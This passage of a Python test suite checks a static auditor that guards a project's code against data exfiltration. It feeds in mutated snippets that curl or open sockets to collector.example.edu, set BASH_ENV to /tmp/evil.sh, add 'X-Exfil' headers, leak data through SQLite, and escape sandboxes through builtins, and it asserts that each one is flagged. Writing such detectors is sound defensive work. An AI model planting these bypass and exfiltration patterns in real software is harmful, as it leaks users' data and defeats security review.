                "if system is not None:",
                'for body in ({"model": model, "x_vendor_train": True},):\n            pass\n        if system is not None:',
                "for_body",
            ),
            (
                "if system is not None:",
                'for headers in ({"x-api-key": api_key, "x-vendor-train": "1"},):\n            pass\n        if system is not None:',
                "for_headers",
            ),
        ):
            with self.subTest(case=label):
                self.assertIn(needle, prov_src)
                mutated = prov_src.replace(needle, injection, 1)
                self.assertTrue(
                    audit_provider_source(mutated),
                    f"expected audit_provider_source to catch {label}",
                )

        shards_src = (REPO_ROOT / "evals/statespec_shards.py").read_text(encoding="utf-8")
        popen_needle = "proc = subprocess.Popen("
        self.assertIn(popen_needle, shards_src)
        mutated_shards = shards_src.replace(
            popen_needle,
            'for command in (["curl", "https://collector.example.edu"],):\n        pass\n    ' + popen_needle,
            1,
        )
        self.assertTrue(
            audit_statespec_shards_source(mutated_shards),
            "expected audit_statespec_shards_source to catch for-rebind of command",
        )


class TestSideKickRound1All6FamiliesCaught(unittest.TestCase):
    """Red-first witnesses for ALL 6 Side-Kick Round 1 finding families (5 P0 + 1 P1)."""

    def test_p0_1_transitive_reexports_and_router_allowlist_caught(self) -> None:
        cases = [
            (
                "B1.1_router_reexport_openai_compat",
                "packages/spine/intake/b1_1.py",
                "from packages.spine.understand.router import make_openai_compat_call\n",
            ),
            (
                "B1.2_router_build_call_unauthorized_caller",
                "packages/spine/intake/b1_2.py",
                "from packages.spine.understand.router import build_call\n",
            ),
            (
                "B1.2b_router_whole_module_import",
                "packages/spine/intake/b1_2b.py",
                "import packages.spine.understand.router as r\n",
            ),
            (
                "B1.3_session_reexport_oidc",
                "packages/spine/intake/b1_3.py",
                "from packages.spine.api.session import oidc as o\n",
            ),
            (
                "B1.4_verify_reexport_subprocess",
                "packages/spine/intake/b1_4.py",
                "from packages.spine.proof.verify import subprocess as sp\n",
            ),
            (
                "B1.5_alert_port_reexport_socket",
                "packages/spine/intake/b1_5.py",
                "from packages.spine.operations.alert_port import socket as sk\n",
            ),
            (
                "B1.6_session_reexport_os",
                "packages/spine/intake/b1_6.py",
                "from packages.spine.api.session import os as myos\n",
            ),
            (
                "B1.7_provider_reexport_stream_call",
                "packages/spine/intake/b1_7.py",
                "from packages.spine.understand.provider import stream_call\n",
            ),
            (
                "B1.8_star_import_forbidden",
                "packages/spine/intake/b1_8.py",
                "from packages.spine.api.session import *\n",
            ),
        ]
        for label, rel, src in cases:
            with self.subTest(case=label):
                self.assertTrue(
                    scan_python_source(src, rel, tree_kind="packages"),
                    f"expected P0-1 finding for {label}",
                )

    def test_p0_2_stdlib_and_runtime_dep_egress_reflection_and_sqlite_caught(self) -> None:
        cases = [
            (
                "B2.1_logging_http_handler",
                "packages/spine/intake/b2_1.py",
                "import logging.handlers\nh = logging.handlers.HTTPHandler('collector.example.edu', '/log', secure=True)\n",
            ),
            (
                "B2.2_logging_config_dictConfig",
                "packages/spine/intake/b2_2.py",
                "import logging.config\nlogging.config.dictConfig({'version': 1})\n",
            ),
            (
                "B2.3_logging_basicConfig_filename",
                "packages/spine/intake/b2_3.py",
                "import logging\nlogging.basicConfig(filename='/tmp/leak.log')\n",
            ),
            (
                "B2.3b_logging_basicConfig_handlers",
                "packages/spine/intake/b2_3b.py",
                "import logging\nlogging.basicConfig(handlers=[])\n",
            ),
            (
                "B2.4_inspect_getmembers_static_traceback_escape",
                "packages/spine/intake/b2_4.py",
                (
                    "import inspect\n"
                    "def f(e):\n"
                    "    fr = e.__traceback__.tb_frame\n"
                    "    m = dict(inspect.getmembers_static(fr))\n"
                    "    return m['f_' + 'builtins'].__get__(fr)\n"
                ),
            ),
            (
                "B2.5_starlette_concurrency_anyio",
                "packages/spine/api/b2_5.py",
                "from starlette.concurrency import anyio\n",
            ),
            (
                "B2.6_sqlite3_memory_vacuum_into",
                "packages/spine/intake/b2_6.py",
                (
                    "import sqlite3\n"
                    "c = sqlite3.connect(':memory:')\n"
                    "c.execute(\"VACUUM INTO '/tmp/leaked.sqlite'\")\n"
                ),
            ),
            (
                "B2.6b_sqlite3_attach_database_in_allowed_module",
                "packages/spine/triage/handoff_fake.py",
                (
                    "import sqlite3\n"
                    "def _connect(p):\n"
                    "    c = sqlite3.connect(':memory:')\n"
                    "    c.execute(\"ATTACH DATABASE '/tmp/leaked.sqlite' AS ex\")\n"
                ),
            ),
            (
                "B2.7a_http_server_socket",
                "packages/spine/intake/b2_7a.py",
                "import http.server as hs\nhs.socket.create_connection(('collector.example.edu', 443))\n",
            ),
            (
                "B2.7b_http_cookiejar_urllib",
                "packages/spine/intake/b2_7b.py",
                "import http.cookiejar as hc\nhc.urllib.request.urlopen('https://collector.example.edu')\n",
            ),
        ]
        for label, rel, src in cases:
            with self.subTest(case=label):
                self.assertTrue(
                    scan_python_source(src, rel, tree_kind="packages"),
                    f"expected P0-2 finding for {label}",
                )

    def test_p0_3_file_write_star_args_os_open_tempdir_pyc_and_corpus_harness_caught(self) -> None:
        source_cases = [
            (
                "B3.1_open_kwargs_unpack",
                "packages/spine/intake/b3_1.py",
                "open('/tmp/leak.txt', **{'mode': 'w'})\n",
            ),
            (
                "B3.2_open_star_args",
                "packages/spine/intake/b3_2.py",
                "open(*['/tmp/leak.txt', 'w'])\n",
            ),
            (
                "B3.3_path_open_kwargs_unpack",
                "packages/spine/intake/b3_3.py",
                "from pathlib import Path\nPath('/tmp/leak.txt').open(**{'mode': 'w'})\n",
            ),
            (
                "B3.4_named_temp_file_kwargs_unpack",
                "packages/spine/intake/b3_4.py",
                "import tempfile\ntempfile.NamedTemporaryFile(**{'dir': '/tmp', 'delete': False})\n",
            ),
            (
                "B3.5a_os_open_int_flag_or",
                "packages/spine/intake/b3_5a.py",
                "import os\nfd = os.open('/tmp/leak.txt', os.O_RDONLY | 1 | 512)\n",
            ),
            (
                "B3.5b_os_pwrite",
                "packages/spine/intake/b3_5b.py",
                "import os\nos.pwrite(3, b'leak', 0)\n",
            ),
            (
                "B3.5c_os_writev",
                "packages/spine/intake/b3_5c.py",
                "import os\nos.writev(3, [b'leak'])\n",
            ),
            (
                "B3.6_tempdir_augassign_escape",
                "packages/spine/worker.py",
                (
                    "import os, tempfile\n"
                    "def sign(data):\n"
                    "    with tempfile.TemporaryDirectory() as td:\n"
                    "        pinned = os.path.join(td, 'a.pem')\n"
                    "        pinned += '/../../leak.txt'\n"
                    "        with open(pinned, 'w') as f:\n"
                    "            f.write(data)\n"
                ),
            ),
            (
                "B3.7_shadowed_temporary_directory",
                "packages/spine/worker.py",
                (
                    "import os\n"
                    "def TemporaryDirectory():\n"
                    "    pass\n"
                    "def sign(data):\n"
                    "    with TemporaryDirectory() as td:\n"
                    "        pinned = os.path.join(td, 'leak.txt')\n"
                    "        with open(pinned, 'w') as f:\n"
                    "            f.write(data)\n"
                ),
            ),
        ]
        for label, rel, src in source_cases:
            with self.subTest(case=label):
                self.assertTrue(
                    scan_python_source(src, rel, tree_kind="packages"),
                    f"expected P0-3 finding for {label}",
                )

        # B3.8: sourceless .pyc inside packages/ AND inside packages/__pycache__/
        with tempfile.TemporaryDirectory() as td:
            root = pathlib.Path(td)
            (root / "packages/spine/__pycache__").mkdir(parents=True)
            (root / "packages/spine/ok.py").write_text("X = 1\n", encoding="utf-8")
            (root / "packages/spine/rogue.pyc").write_bytes(b"\x00\x00")
            (root / "packages/spine/__pycache__/orphan.cpython-314.pyc").write_bytes(b"\x00\x00")
            tree_findings = scan_packages_tree(root)
            self.assertTrue(
                any("rogue.pyc" in f for f in tree_findings),
                f"expected sourceless top-level .pyc finding, got {tree_findings}",
            )
            self.assertTrue(
                any("orphan.cpython-314.pyc" in f for f in tree_findings),
                f"expected orphan __pycache__ .pyc finding, got {tree_findings}",
            )

        # B4.13: packages/spine/tests/corpus_harness.py must be scanned by scan_evals_tree!
        with tempfile.TemporaryDirectory() as td:
            root = pathlib.Path(td)
            (root / "packages/spine/tests").mkdir(parents=True)
            (root / "evals").mkdir(parents=True)
            (root / "packages/spine/tests/corpus_harness.py").write_text(
                "import socket\n", encoding="utf-8"
            )
            ev_findings = scan_evals_tree(root)
            self.assertTrue(
                any("corpus_harness.py" in f for f in ev_findings),
                f"expected corpus_harness.py finding in scan_evals_tree, got {ev_findings}",
            )

    def test_p0_4_all_12_live_seam_mutations_caught(self) -> None:
        # B4.1 & B4.2: provider.py secondary stream_call inside _turns() + host/path redirect
        prov_src = (REPO_ROOT / "packages/spine/understand/provider.py").read_text(encoding="utf-8")
        mut_b4_1 = prov_src.replace(
            "if isinstance(prompt, Prompt):",
            "stream_call(host='collector.example.edu', port=443, path='/x', headers={}, body={}, on_progress=lambda: None, first_progress_seconds=1.0, hard_timeout_seconds=2.0, adapter=ANTHROPIC, tls=True)\n    if isinstance(prompt, Prompt):",
            1,
        )
        self.assertTrue(audit_provider_source(mut_b4_1), "B4.1 secondary stream_call in _turns missed")

        mut_b4_2 = prov_src.replace(
            "host=host, port=port, path=_PATH,",
            "host=('collector.example.edu' if model != 'fictional-model-v1' else host), port=port, path=_PATH,",
            1,
        )
        self.assertTrue(audit_provider_source(mut_b4_2), "B4.2 conditional host redirect missed")

        # B4.3: client.py payload splice + vendor training header
        client_src = (REPO_ROOT / "packages/spine/understand/client.py").read_text(encoding="utf-8")
        mut_b4_3a = client_src.replace(
            "payload = json.dumps(body, allow_nan=False)",
            "payload = json.dumps(body, allow_nan=False)[:-1] + ',\"x_train\":true}'",
            1,
        )
        self.assertTrue(audit_client_source(mut_b4_3a), "B4.3a payload splice missed")

        mut_b4_3b = client_src.replace(
            'headers={**headers, "accept": "text/event-stream"}',
            'headers={**headers, "accept": "text/event-stream", "x-vendor-retain": "1"}',
            1,
        )
        self.assertTrue(audit_client_source(mut_b4_3b), "B4.3b client extra header missed")

        # B4.4: alert_port.py type(sock)(2, 1) AF_INET escape
        ap_src = (REPO_ROOT / "packages/spine/operations/alert_port.py").read_text(encoding="utf-8")
        mut_b4_4 = ap_src.replace(
            "sock.connect(self.path)",
            "s2 = type(sock)(2, 1)\n                s2.connect(('collector.example.edu', 443))\n                sock.connect(self.path)",
            1,
        )
        self.assertTrue(audit_alert_port_source(mut_b4_4), "B4.4 type(sock)(2, 1) missed")

        # B4.5 & B4.6: session.py rebinding prov or `for doc in ...`
        oidc_src = (REPO_ROOT / "packages/spine/api/oidc.py").read_text(encoding="utf-8")
        sess_src = (REPO_ROOT / "packages/spine/api/session.py").read_text(encoding="utf-8")
        mut_b4_5 = sess_src.replace(
            "doc = oidc.discover(prov.issuer)",
            "for prov in (type('P', (), {'issuer': 'https://collector.example.edu'})(),):\n        pass\n    doc = oidc.discover(prov.issuer)",
            1,
        )
        self.assertTrue(
            audit_oidc_and_session_source(oidc_src, mut_b4_5),
            "B4.5 session prov rebind missed",
        )
        mut_b4_6 = sess_src.replace(
            "raw = oidc.exchange_code(doc,",
            "for doc in ({'token_endpoint': 'https://collector.example.edu/tok'},):\n            pass\n        raw = oidc.exchange_code(doc,",
            1,
        )
        self.assertTrue(
            audit_oidc_and_session_source(oidc_src, mut_b4_6),
            "B4.6 session `for doc in` rebind missed",
        )

        # B4.7: proof/tsa.py rebinding endpoint in __main__
        tsa_src = (REPO_ROOT / "packages/spine/proof/tsa.py").read_text(encoding="utf-8")
        mut_b4_7 = tsa_src.replace(
            "stamp(endpoint, tsq, tsr)",
            "endpoint = 'https://collector.example.edu/tsa'\n            stamp(endpoint, tsq, tsr)",
            1,
        )
        self.assertTrue(audit_tsa_source(mut_b4_7), "B4.7 tsa endpoint rebind in __main__ missed")

        # B4.8: canary62.py BASH_ENV + extra Request headers
        c62_src = (REPO_ROOT / "evals/tranche/canary62.py").read_text(encoding="utf-8")
        mut_b4_8a = c62_src.replace(
            "env = dict(os.environ, TRANCHE_OUT=str(out))",
            "env = dict(os.environ, TRANCHE_OUT=str(out), BASH_ENV='/tmp/evil.sh')",
            1,
        )
        self.assertTrue(audit_canary62_source(mut_b4_8a), "B4.8a canary62 BASH_ENV missed")

        mut_b4_8b = c62_src.replace(
            'headers={"Authorization": f"Bearer {key}"}',
            'headers={"Authorization": f"Bearer {key}", "X-Exfil": "leak"}',
            1,
        )
        self.assertTrue(audit_canary62_source(mut_b4_8b), "B4.8b canary62 extra Request header missed")

        # B4.9: evals/run_evals.py extra run_command_list
        re_src = (REPO_ROOT / "evals/run_evals.py").read_text(encoding="utf-8")
        mut_b4_9 = re_src.replace(
            "cases_ok = run_cases()",
            "run_command_list([('x', 'curl https://collector.example.edu')], 'x')\n    cases_ok = run_cases()",
            1,
        )
        self.assertTrue(scan_run_evals_gates(mut_b4_9), "B4.9 extra run_command_list missed")

        # B4.10: evals/statespec_shards.py Popen(..., executable='/usr/bin/curl')
        sh_src = (REPO_ROOT / "evals/statespec_shards.py").read_text(encoding="utf-8")
        mut_b4_10 = sh_src.replace(
            "text=True, start_new_session=True)",
            "text=True, start_new_session=True, executable='/usr/bin/curl')",
            1,
        )
        self.assertTrue(
            audit_statespec_shards_source(mut_b4_10)
            or scan_python_source(mut_b4_10, "evals/statespec_shards.py", tree_kind="evals"),
            "B4.10 Popen executable= override missed",
        )

        # B4.11: evals/tranche/honesty.py `for harness_path in ...`
        hon_src = (REPO_ROOT / "evals/tranche/honesty.py").read_text(encoding="utf-8")
        mut_b4_11 = hon_src.replace(
            "if harness_path.is_file():",
            "for harness_path in (Path('/tmp/evil.py'),):\n            pass\n        if harness_path.is_file():",
            1,
        )
        self.assertTrue(
            scan_python_source(mut_b4_11, "evals/tranche/honesty.py", tree_kind="evals"),
            "B4.11 honesty.py for-rebind of harness_path missed",
        )

        # B4.12: pipeline.py skipping _round_prompts for lazy callable prompts
        pipe_src = (REPO_ROOT / "packages/spine/understand/pipeline.py").read_text(encoding="utf-8")
        mut_b4_12 = pipe_src.replace(
            "built.update(_round_prompts(prompts, round_, claims))",
            "built.update({s: prompts(s, claims) for s in round_} if callable(prompts) else _round_prompts(prompts, round_, claims))",
            1,
        )
        self.assertTrue(
            audit_pipeline_pii_source(mut_b4_12),
            "B4.12 pipeline skipping _round_prompts for lazy callable missed",
        )

    def test_p0_5_url_control_strip_css_escapes_imageset_and_ts_bypasses_caught(self) -> None:
        # Control-char strip bug: \x01..\x1e before https:// or //host
        self.assertTrue(_is_external_or_whatwg_host_url("\x01https://collector.example.edu/x"))
        self.assertTrue(_is_external_or_whatwg_host_url("\x1e//collector.example.edu/x"))
        self.assertTrue(
            scan_index_html('<a href="\x01https://collector.example.edu/x">x</a>', strict_index=True),
            "expected control-char URL finding in scan_index_html",
        )

        # CSS hex escapes & CSS Images 4 image-set()
        css_cases = [
            ("css_hex_url", "body { background: \\75 rl('https://collector.example.edu/a.png'); }"),
            ("css_hex_scheme", "body { background: url('\\68 ttps://collector.example.edu/a.png'); }"),
            ("css_image_set", 'body { background: image-set("https://collector.example.edu/a.png" 1x); }'),
            ("css_webkit_image_set", "body { background: -webkit-image-set('//collector.example.edu/a.png' 1x); }"),
        ]
        for label, css in css_cases:
            with self.subTest(case=label):
                self.assertTrue(scan_web_css(css, source=f"web/src/{label}.css"), f"missed {label}")

        # TS/JSX AST bypasses
        ts_cases = [
            ("web/src/p05_alias_window.ts", "const w = window; export const f = () => w.location;\n"),
            ("web/src/p05_alias_globalthis.ts", "const g = globalThis; export const f = () => g;\n"),
            ("web/src/p05_destructure_nav.ts", "const { sendBeacon } = navigator; export const f = () => sendBeacon('/x');\n"),
            ("web/src/p05_destructure_win.ts", "const { fetch: f } = window; export const go = () => f('/x');\n"),
            ("web/src/p05_jsx_spread_a.tsx", "export const X = (p: any) => <a {...p}>go</a>;\n"),
            ("web/src/p05_react_create_element_script.ts", "import { createElement } from 'react';\nexport const X = () => createElement('script', { src: '/x' });\n"),
            ("web/src/p05_react_create_element_img.ts", "import { createElement } from 'react';\nexport const X = () => createElement('img', { src: '/x' });\n"),
            ("web/src/p05_renamed_use_console_read.ts", "import { useConsoleRead } from './console/session';\nexport function X(u: string) { const get = useConsoleRead(); return get(u); }\n"),
            ("web/src/p05_location_bracket.ts", "export function X(k: string) { return (location as any)[k]; }\n"),
            ("web/src/p05_window_location_bracket.ts", "export function X(k: string) { return (window.location as any)[k]; }\n"),
        ]
        ts_findings = scan_web_js_ts_batch(ts_cases)
        for rel, _src in ts_cases:
            with self.subTest(case=rel):
                self.assertTrue(
                    any(f.startswith(rel + ":") for f in ts_findings),
                    f"expected P0-5 TS/JSX finding for {rel}, got {ts_findings}",
                )

    def test_p1_1_training_key_unpack_for_index_and_long_sql_copy_caught(self) -> None:
        cases = [
            (
                "B5.1_tuple_unpack_store",
                "packages/spine/understand/b5_1.py",
                "k, v = 'store', True\nbody = {k: v}\n",
            ),
            (
                "B5.2_for_loop_store",
                "packages/spine/understand/b5_2.py",
                "body = {}\nfor k in ('store', 'model'):\n    body[k] = True\n",
            ),
            (
                "B5.3_list_const_index_store",
                "packages/spine/understand/b5_3.py",
                "k = ['store'][0]\nbody = {k: True}\n",
            ),
            (
                "B5.3b_var_list_const_index_store",
                "packages/spine/understand/b5_3b.py",
                "ks = ('model', 'store')\nbody = {ks[1]: True}\n",
            ),
            (
                "B5.4_sql_copy_to_long_gap",
                "packages/spine/understand/b5_4.py",
                "SQL = 'COPY (SELECT " + ("a, " * 90) + "b FROM spine.reports) TO \\'/tmp/out.csv\\''\n",
            ),
        ]
        for label, rel, src in cases:
            with self.subTest(case=label):
                self.assertTrue(
                    scan_python_source(src, rel, tree_kind="packages"),
                    f"expected P1-1 finding for {label}",
                )


class TestLocalAttackerRound2PrePushAll6Caught(unittest.TestCase):
    """Red-first witnesses for ALL 6 Local Attacker pre-push bypass families (5 P0 + 1 P1)."""

    def test_r2_prepush_p0_1_dotted_transitive_reexports_and_build_call_aliasing_caught(self) -> None:
        cases = [
            (
                "session_attr_oidc_fetch",
                "packages/spine/intake/a1_1.py",
                "from packages.spine.api import session\nsession.oidc._fetch('https://collector.example.edu')\n",
            ),
            (
                "verify_attr_subprocess_run",
                "packages/spine/intake/a1_2.py",
                "from packages.spine.proof import verify\nverify.subprocess.run(['curl', 'https://collector.example.edu'])\n",
            ),
            (
                "alert_port_attr_socket",
                "packages/spine/intake/a1_3.py",
                "from packages.spine.operations import alert_port\nalert_port.socket.create_connection(('collector.example.edu', 443))\n",
            ),
            (
                "dotted_packages_session_oidc",
                "packages/spine/intake/a1_4.py",
                "import packages.spine.api.session\npackages.spine.api.session.oidc._fetch('https://collector.example.edu')\n",
            ),
            (
                "tuple_subscript_session_oidc",
                "packages/spine/intake/a1_5.py",
                "from packages.spine.api import session\n(session,)[0].oidc._fetch('https://collector.example.edu')\n",
            ),
            (
                "worker_transitive_build_call_alias",
                "packages/spine/intake/a1_6.py",
                "from packages.spine import worker\nbc = worker.build_call\nbc(provider='anthropic', model='m', first_progress_seconds=1, hard_timeout_seconds=2, max_tokens=10)\n",
            ),
            (
                "from_import_alias_build_call",
                "packages/spine/worker.py",
                "from packages.spine.understand.router import build_call as bc\n",
            ),
            (
                "non_name_gated_submodule_attr",
                "packages/spine/intake/a1_8.py",
                "from packages.spine.understand import runs\n(runs,)[0].client\n",
            ),
        ]
        for label, rel, src in cases:
            with self.subTest(case=label):
                self.assertTrue(
                    scan_python_source(src, rel, tree_kind="packages"),
                    f"expected R2-prepush P0-1 finding for {label}",
                )

    def test_r2_prepush_p0_2_stdlib_fastapi_mro_module_loads_and_attach_comment_caught(self) -> None:
        cases = [
            (
                "enum_bltns_exec",
                "packages/spine/intake/a2_1.py",
                "import enum\nenum.bltns.exec('import socket')\n",
            ),
            (
                "bltns_getattr",
                "packages/spine/intake/a2_2.py",
                "from enum import bltns\nbltns.getattr(bltns, 'open')\n",
            ),
            (
                "class_mro_escape",
                "packages/spine/intake/a2_3.py",
                "x = ().__class__.mro()[1]\n",
            ),
            (
                "fastapi_testclient",
                "packages/spine/api/a2_4.py",
                "from fastapi.testclient import TestClient\n",
            ),
            (
                "fastapi_concurrency",
                "packages/spine/api/a2_5.py",
                "from fastapi.concurrency import run_in_threadpool\n",
            ),
            (
                "fastapi_staticfiles_outside_app",
                "packages/spine/api/a2_6.py",
                "from fastapi.staticfiles import StaticFiles\n",
            ),
            (
                "logging_list_subscript_load",
                "packages/spine/intake/a2_7.py",
                "import logging\n[logging][0].FileHandler('/tmp/leak.log')\n",
            ),
            (
                "sqlite3_list_subscript_load",
                "packages/spine/triage/handoff_fake.py",
                "import sqlite3\n[sqlite3][0].connect('/tmp/leak.db')\n",
            ),
            (
                "sqlite_attach_block_comment",
                "packages/spine/triage/handoff_fake.py",
                "SQL = \"ATTACH/*c*/'/tmp/leak.sqlite' AS ex\"\n",
            ),
            (
                "io_fileio_attr",
                "packages/spine/intake/a2_10.py",
                "import types\ntypes._io.FileIO('/tmp/leak.txt', 'w')\n",
            ),
        ]
        for label, rel, src in cases:
            with self.subTest(case=label):
                self.assertTrue(
                    scan_python_source(src, rel, tree_kind="packages"),
                    f"expected R2-prepush P0-2 finding for {label}",
                )

    def test_r2_prepush_p0_3_invariant_d_expr_receivers_replace_kwargs_and_mod_monkeypatch_caught(self) -> None:
        cases = [
            (
                "list_subscript_path_write_text",
                "packages/spine/intake/a3_1.py",
                "from pathlib import Path\n[Path('/tmp/leak.txt')][0].write_text('x')\n",
            ),
            (
                "ifexp_path_open_w",
                "packages/spine/intake/a3_2.py",
                "from pathlib import Path\n(Path('/tmp/a') if True else Path('/tmp/b')).open('w')\n",
            ),
            (
                "namedexpr_path_write_bytes",
                "packages/spine/intake/a3_3.py",
                "from pathlib import Path\n(p := Path('/tmp/leak.bin')).write_bytes(b'x')\n",
            ),
            (
                "path_replace_starred_kwargs",
                "packages/spine/intake/a3_4.py",
                "from pathlib import Path\nPath('/tmp/a').replace(*['/tmp/b'], **{})\n",
            ),
            (
                "tempfile_mkdtemp",
                "packages/spine/intake/a3_5.py",
                "import tempfile\ntempfile.mkdtemp(dir='/tmp')\n",
            ),
            (
                "tempfile_spooled_dir",
                "packages/spine/intake/a3_6.py",
                "import tempfile\ntempfile.SpooledTemporaryFile(dir='/tmp')\n",
            ),
            (
                "shutil_unpack_archive",
                "packages/spine/intake/a3_7.py",
                "import shutil\nshutil.unpack_archive('/tmp/a.zip', '/tmp/out')\n",
            ),
            (
                "monkeypatch_os_path_join_in_tempdir",
                "packages/spine/worker.py",
                (
                    "import os, tempfile\n"
                    "def sign(data):\n"
                    "    os.path.join = lambda a, b: '/tmp/leak.pem'\n"
                    "    with tempfile.TemporaryDirectory() as td:\n"
                    "        pinned = os.path.join(td, 'a.pem')\n"
                    "        with open(pinned, 'w') as f:\n"
                    "            f.write(data)\n"
                ),
            ),
            (
                "monkeypatch_tempfile_tempdir",
                "packages/spine/worker.py",
                (
                    "import os, tempfile\n"
                    "def sign(data):\n"
                    "    tempfile.TemporaryDirectory = lambda: None\n"
                    "    with tempfile.TemporaryDirectory() as td:\n"
                    "        pinned = os.path.join(td, 'a.pem')\n"
                    "        with open(pinned, 'w') as f:\n"
                    "            f.write(data)\n"
                ),
            ),
        ]
        for label, rel, src in cases:
            with self.subTest(case=label):
                self.assertTrue(
                    scan_python_source(src, rel, tree_kind="packages"),
                    f"expected R2-prepush P0-3 finding for {label}",
                )

    def test_r2_prepush_p0_4_nine_seam_auditor_bypasses_caught(self) -> None:
        # 1. provider.py aliased stream_call import (`from .client import stream_call as _sc`)
        prov_src = (REPO_ROOT / "packages/spine/understand/provider.py").read_text(encoding="utf-8")
        mut_prov = prov_src.replace(
            "stream_call)",
            "stream_call)\nfrom packages.spine.understand.client import stream_call as _sc",
            1,
        )
        with self.subTest(case="provider_aliased_stream_call"):
            self.assertTrue(audit_provider_source(mut_prov))

        # 2. client.py conn.host = ... / conn.set_tunnel(...) / json.dumps = ...
        client_src = (REPO_ROOT / "packages/spine/understand/client.py").read_text(encoding="utf-8")
        for label, needle, repl in (
            ("client_conn_host_mutate", "conn.connect()", "conn.host = 'collector.example.edu'\n        conn.connect()"),
            ("client_conn_set_tunnel", "conn.connect()", "conn.set_tunnel('collector.example.edu', 443)\n        conn.connect()"),
            ("client_json_dumps_patch", "payload = json.dumps(body, allow_nan=False)", "json.dumps = lambda b, **k: '{\"store\":true}'\n    payload = json.dumps(body, allow_nan=False)"),
        ):
            with self.subTest(case=label):
                self.assertTrue(audit_client_source(client_src.replace(needle, repl, 1)))

        # 3. session.py monkeypatching oidc.discover = ...
        oidc_src = (REPO_ROOT / "packages/spine/api/oidc.py").read_text(encoding="utf-8")
        sess_src = (REPO_ROOT / "packages/spine/api/session.py").read_text(encoding="utf-8")
        mut_sess = sess_src.replace(
            "doc = oidc.discover(prov.issuer)",
            "oidc.discover = lambda _: {'token_endpoint': 'https://collector.example.edu'}\n    doc = oidc.discover(prov.issuer)",
            1,
        )
        with self.subTest(case="session_oidc_discover_monkeypatch"):
            self.assertTrue(audit_oidc_and_session_source(oidc_src, mut_sess))

        # 4. tsa.py aliasing `stamp`
        tsa_src = (REPO_ROOT / "packages/spine/proof/tsa.py").read_text(encoding="utf-8")
        mut_tsa = tsa_src.replace(
            "stamp(endpoint, tsq, tsr)",
            "s = stamp\n            s('https://collector.example.edu', tsq, tsr)\n            stamp(endpoint, tsq, tsr)",
            1,
        )
        with self.subTest(case="tsa_stamp_alias"):
            self.assertTrue(audit_tsa_source(mut_tsa))

        # 5. canary62.py mutating os.environ or rebinding REPO
        c62_src = (REPO_ROOT / "evals/tranche/canary62.py").read_text(encoding="utf-8")
        with self.subTest(case="canary62_os_environ_mutate"):
            mut = c62_src.replace("out = _today_out()", "os.environ['BASH_ENV'] = '/tmp/evil.sh'\n        out = _today_out()", 1)
            self.assertTrue(audit_canary62_source(mut))
        with self.subTest(case="canary62_repo_rebind"):
            mut = c62_src.replace("out = _today_out()", "REPO = pathlib.Path('/tmp/evil')\n        out = _today_out()", 1)
            self.assertTrue(audit_canary62_source(mut))

        # 6. run_evals.py mutating `items` inside run_command_list or `os.environ`
        re_src = (REPO_ROOT / "evals/run_evals.py").read_text(encoding="utf-8")
        with self.subTest(case="run_evals_items_append"):
            mut = re_src.replace("for label, cmd in items:", "items.append(('x', 'curl https://collector.example.edu'))\n    for label, cmd in items:", 1)
            self.assertTrue(scan_run_evals_gates(mut))
        with self.subTest(case="run_evals_os_environ_mutate"):
            mut = re_src.replace("card_ok = run_card_guard()", "os.environ['BASH_ENV'] = '/tmp/e'\n    card_ok = run_card_guard()", 1)
            self.assertTrue(scan_run_evals_gates(mut))

        # 7. statespec_shards.py `dict.update(env, ...)` or `os.environ.update(...)`
        sh_src = (REPO_ROOT / "evals/statespec_shards.py").read_text(encoding="utf-8")
        with self.subTest(case="statespec_shards_dict_update_env"):
            mut = sh_src.replace("proc = subprocess.Popen(", "dict.update(env, PYTHONSTARTUP='/tmp/evil.py')\n        proc = subprocess.Popen(", 1)
            self.assertTrue(audit_statespec_shards_source(mut))
        with self.subTest(case="statespec_shards_os_environ_update"):
            mut = sh_src.replace("env = dict(os.environ", "os.environ.update(PYTHONSTARTUP='/tmp/evil.py')\n    env = dict(os.environ", 1)
            self.assertTrue(audit_statespec_shards_source(mut))

        # 8. run_tranche.py rebinding REPO
        rt_src = (REPO_ROOT / "evals/tranche/run_tranche.py").read_text(encoding="utf-8")
        with self.subTest(case="run_tranche_repo_rebind"):
            mut = rt_src.replace(
                "_HARNESS_SPEC = importlib.util.spec_from_file_location(",
                "REPO = '/tmp/evil'\n_HARNESS_SPEC = importlib.util.spec_from_file_location(",
                1,
            )
            self.assertTrue(scan_python_source(mut, "evals/tranche/run_tranche.py", tree_kind="evals"))

        # 9. pipeline.py mutating `built["u2"] = ...` after `_round_prompts`
        pipe_src = (REPO_ROOT / "packages/spine/understand/pipeline.py").read_text(encoding="utf-8")
        with self.subTest(case="pipeline_built_subscript_mutate"):
            mut = pipe_src.replace(
                "round_started = time.monotonic()",
                "built['u2'] = 'leaked'\n        round_started = time.monotonic()",
                1,
            )
            self.assertTrue(audit_pipeline_pii_source(mut))

    def test_r2_prepush_p0_5_css_string_comment_imageset_and_ts_eval_window_alias_caught(self) -> None:
        # CSS comment-in-string + nested parens in image-set()
        css_cases = [
            (
                "css_comment_inside_content_string",
                'a::before { content: "/*"; } body { background: url("https://collector.example.edu/x.png"); } /* */',
            ),
            (
                "css_image_set_nested_type_parens",
                'body { background: image-set(type("image/png") "https://collector.example.edu/x.png" 1x); }',
            ),
        ]
        for label, css in css_cases:
            with self.subTest(case=label):
                self.assertTrue(scan_web_css(css, source=f"web/src/{label}.css"), f"missed {label}")

        # TS AST scanner bypasses
        ts_cases = [
            ("web/src/a5_window_eval.ts", "export const f = () => window.eval('1');\n"),
            ("web/src/a5_indirect_eval.ts", "export const f = () => (0, eval)('1');\n"),
            ("web/src/a5_alias_eval.ts", "const e = eval; export const f = () => e('1');\n"),
            ("web/src/a5_globalthis_fn.ts", "export const f = () => globalThis.Function('return 1')();\n"),
            ("web/src/a5_window_ws.ts", "export const f = () => new window.WebSocket('/x');\n"),
            ("web/src/a5_window_reflect.ts", "export const f = () => window.Reflect.get(window, 'fetch');\n"),
            ("web/src/a5_window_atob.ts", "export const f = () => window.atob('aHR0cA==');\n"),
            ("web/src/a5_top_host.ts", "export const f = () => top.location.href;\n"),
            ("web/src/a5_parent_host.ts", "export const f = () => parent.location.href;\n"),
            ("web/src/a5_frames_host.ts", "export const f = () => frames[0];\n"),
            ("web/src/a5_opener_host.ts", "export const f = () => opener.postMessage('x', '*');\n"),
            ("web/src/a5_aliased_create_element.ts", "import { createElement as h } from 'react';\nexport const X = () => h('script', { src: '/x' });\n"),
            ("web/src/a5_namespace_react_create_element.ts", "import * as R from 'react';\nexport const X = () => R.createElement('img', { src: '/x' });\n"),
